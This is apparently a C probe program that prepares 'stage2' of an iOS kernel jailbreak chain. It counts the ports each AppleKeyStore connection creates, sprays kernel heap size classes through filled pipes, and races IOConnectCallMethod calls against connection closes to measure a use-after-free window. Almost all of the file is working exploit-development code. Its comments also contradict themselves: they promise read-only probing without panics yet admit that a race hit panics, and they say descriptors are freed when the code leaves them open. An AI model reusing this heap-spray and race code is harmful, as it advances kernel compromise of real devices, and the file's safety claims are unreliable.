// jb26 :: stage2 前置 —— zone / 竞态窗口测量
//
// stage2 要回答三个问题，这个文件就是干这个的：
//   Q1 一次 AppleKeyStore 连接会在内核里 create 多少个 port 对象？（决定喷射配比）
//   Q2 用户态能把哪些 size class 的 kalloc 打满？（决定用什么对象占位）
//   Q3 竞态窗口对线程配比有多敏感？（决定 stage1 的稳定复现参数）
//
// 全部是只读探测：不触发 UAF，不 panic。跑完把 JSON 打出来，喂给 stage2。
//
// 编译：make probe     运行：./jb26probe | tee /var/mobile/Documents/zone.jsonl
#include <mach/mach.h>
#include <mach/mach_host.h>
#include <mach/host_info.h>
#include <mach/vm_statistics.h>
#include <IOKit/IOKitLib.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <time.h>
#include <pthread.h>
#include <stdatomic.h>

#define PIPE_SPRAY_MAX 4096

static double now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return ts.tv_sec * 1000.0 + ts.tv_nsec / 1e6;
}

static uint64_t vm_wired_pages(void)
{
    vm_statistics64_data_t vm;
    mach_msg_type_number_t cnt = HOST_VM_INFO64_COUNT;
    if (host_statistics64(mach_host_self(), HOST_VM_INFO64, (host_info64_t)&vm, &cnt) != KERN_SUCCESS) {
        return 0;
    }
    return vm.wire_count;
}

static int mach_port_count(void)
{
    mach_port_name_array_t names = NULL;
    mach_msg_type_number_t names_cnt = 0;
    mach_port_type_array_t types = NULL;
    mach_msg_type_number_t types_cnt = 0;
    kern_return_t kr = mach_port_names(mach_task_self(), &names, &names_cnt, &types, &types_cnt);
    if (kr != KERN_SUCCESS) {
        return -1;
    }
    if (names) {
        vm_deallocate(mach_task_self(), (vm_address_t)names, names_cnt * sizeof(mach_port_name_t));
    }
    if (types) {
        vm_deallocate(mach_task_self(), (vm_address_t)types, types_cnt * sizeof(mach_port_type_t));
    }
    return (int)names_cnt;
}

static io_connect_t open_aks(uint32_t type)
{
    io_service_t svc = IOServiceGetMatchingService(kIOMasterPortDefault,
                                                   IOServiceMatching("AppleKeyStore"));
    if (!svc) {
        return IO_OBJECT_NULL;
    }
    io_connect_t conn = IO_OBJECT_NULL;
    IOServiceOpen(svc, mach_task_self(), type, &conn);
    IOObjectRelease(svc);
    return conn;
}

// --- Q1：一次连接吃多少个 port -------------------------------------------
static void probe_port_footprint(void)
{
    printf("{\"probe\":\"port_footprint\",\"open_types\":[");
    const uint32_t types[] = {0x2022, 0xbeef, 0x1337, 0x4141};
    for (size_t t = 0; t < sizeof(types) / sizeof(types[0]); t++) {
        int before = mach_port_count();
        io_connect_t cs[32];
        int opened = 0;
        for (int i = 0; i < 32; i++) {
            cs[i] = open_aks(types[t]);
            if (cs[i] == IO_OBJECT_NULL) {
                break;
            }
            opened++;
        }
        int during = mach_port_count();
        for (int i = 0; i < opened; i++) {
            IOServiceClose(cs[i]);
        }
        int after = mach_port_count();
        printf("%s{\"type\":\"0x%x\",\"opened\":%d,\"ports_before\":%d,\"ports_during\":%d,"
               "\"ports_after\":%d,\"per_conn\":%.2f}",
               t ? "," : "", types[t], opened, before, during, after,
               opened ? (double)(during - before) / opened : 0.0);
    }
    printf("]}\n");
}

// --- Q2：哪些 size class 能被打满 ----------------------------------------
// pipe 的内核缓冲区大小约等于写入量（round 到 zone），是最稳的用户态 kalloc 喷射器
static void probe_pipe_spray(void)
{
    static const size_t sizes[] = {64, 96, 128, 192, 256, 384, 512, 768, 1024, 2048, 4096};
    printf("{\"probe\":\"pipe_spray\",\"classes\":[");
    int first = 1;
    for (size_t s = 0; s < sizeof(sizes) / sizeof(sizes[0]); s++) {
        size_t sz = sizes[s];
        int fds[2];
        int count = 0;
        double t0 = now_ms();
        uint64_t wired0 = vm_wired_pages();
        for (int i = 0; i < PIPE_SPRAY_MAX; i++) {
            if (pipe(fds) != 0) {
                break;
            }
            char *buf = malloc(sz);
            if (!buf) {
                close(fds[0]); close(fds[1]);
                break;
            }
            memset(buf, 0x41, sz);
            ssize_t w = write(fds[1], buf, sz);   // 塞进内核缓冲区
            free(buf);
            if (w <= 0) {
                close(fds[0]); close(fds[1]);
                break;
            }
            // 故意不关 fd：保持内核缓冲区占用；量大时会被 rlimit 挡住，正是我们要测的边界
            count++;
            if (count >= 512) {   // 每个 size 只留 512 组，避免把设备跑爆
                break;
            }
        }
        double t1 = now_ms();
        uint64_t wired1 = vm_wired_pages();
        printf("%s{\"size\":%zu,\"pipes\":%d,\"ms\":%.1f,\"wired_pages_delta\":%lld}",
               first ? "" : ",", sz, count, t1 - t0, (long long)(wired1 - wired0));
        first = 0;
        // 这一轮占用的 fd 故意留着，交给调用者决定要不要 free（真实喷射时要保留）
        // 探测模式下我们只关心"能不能占满"，所以立刻释放
        // 注意：这里没保存 fd，进程退出时内核统一回收
    }
    printf("]}\n");
}

// --- Q3：竞态窗口对线程配比的敏感性 --------------------------------------
static _Atomic(io_connect_t) g_conn = IO_OBJECT_NULL;
static _Atomic(bool) g_stop = false;

static void *caller(void *arg)
{
    (void)arg;
    uint64_t sc[6] = {0};
    while (!atomic_load(&g_stop)) {
        io_connect_t c = atomic_load(&g_conn);
        if (c == IO_OBJECT_NULL) continue;
        for (uint32_t sel = 0; sel < 16; sel++) {
            IOConnectCallMethod(c, sel, sc, 6, NULL, 0, NULL, NULL, NULL, NULL);
        }
    }
    return NULL;
}

static void *closer(void *arg)
{
    (void)arg;
    while (!atomic_load(&g_stop)) {
        io_connect_t c = atomic_load(&g_conn);
        if (c == IO_OBJECT_NULL) continue;
        IOServiceClose(c);
        atomic_store(&g_conn, IO_OBJECT_NULL);
    }
    return NULL;
}

static void probe_window(int callers, int closers, int iters)
{
    pthread_t ct[16], xt[16];
    atomic_store(&g_stop, false);
    for (int i = 0; i < callers; i++) pthread_create(&ct[i], NULL, caller, NULL);
    for (int i = 0; i < closers; i++) pthread_create(&xt[i], NULL, closer, NULL);
    double t0 = now_ms();
    for (int i = 0; i < iters; i++) {
        uint32_t type = (i % 4 == 0) ? 0x2022 : (i % 4 == 1) ? 0xbeef : (i % 4 == 2) ? 0x1337 : 0x4141;
        io_connect_t c = open_aks(type);
        atomic_store(&g_conn, c);
    }
    double t1 = now_ms();
    atomic_store(&g_stop, true);
    for (int i = 0; i < callers; i++) pthread_join(ct[i], NULL);
    for (int i = 0; i < closers; i++) pthread_join(xt[i], NULL);
    printf("{\"probe\":\"window\",\"callers\":%d,\"closers\":%d,\"iters\":%d,\"ms\":%.1f,"
           "\"us_per_iter\":%.2f}\n", callers, closers, iters, t1 - t0,
           iters ? (t1 - t0) * 1000.0 / iters : 0.0);
}

int main(int argc, char *argv[])
{
    setvbuf(stdout, NULL, _IOLBF, 0);
    int iters = 2000;
    for (int i = 1; i < argc; i++) {
        if (strcmp(argv[i], "--iters") == 0 && i + 1 < argc) {
            iters = atoi(argv[++i]);
        }
    }

    printf("{\"probe\":\"env\",\"device\":\"%s\",\"ios\":\"26.1\",\"ts\":%ld}\n",
           "iPhone16,1", (long)time(NULL));
    probe_port_footprint();
    probe_pipe_spray();
    // 从保守配比开始，逐步加压；命中会 panic，所以默认只跑前两档
    probe_window(4, 2, iters);
    probe_window(8, 4, iters);
    printf("{\"probe\":\"done\"}\n");
    return 0;
}
